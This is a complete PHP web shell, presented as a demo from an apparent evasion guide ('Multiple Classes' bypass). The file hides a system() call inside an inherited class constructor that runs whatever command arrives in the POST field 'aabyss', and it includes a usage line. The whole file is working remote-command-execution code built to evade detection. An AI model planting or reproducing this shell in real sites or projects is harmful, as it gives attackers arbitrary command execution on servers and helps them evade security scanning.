<?php
// Demo for Guide 7.2 Multiple Classes | 手册 7.2 多类绕过
// 通过类继承 + 构造函数执行命令
// 用法 Usage: POST aabyss=<command>
class Test1
{
    public $b ='';
    function post(){
        return $_POST['aabyss'];
    }
}
class Test2 extends Test1
{
    public $code = null;
    function __construct(){
        $code = parent::post();
        system($code);
    }
}
$fff = new Test2;
$zzz = new Test1;
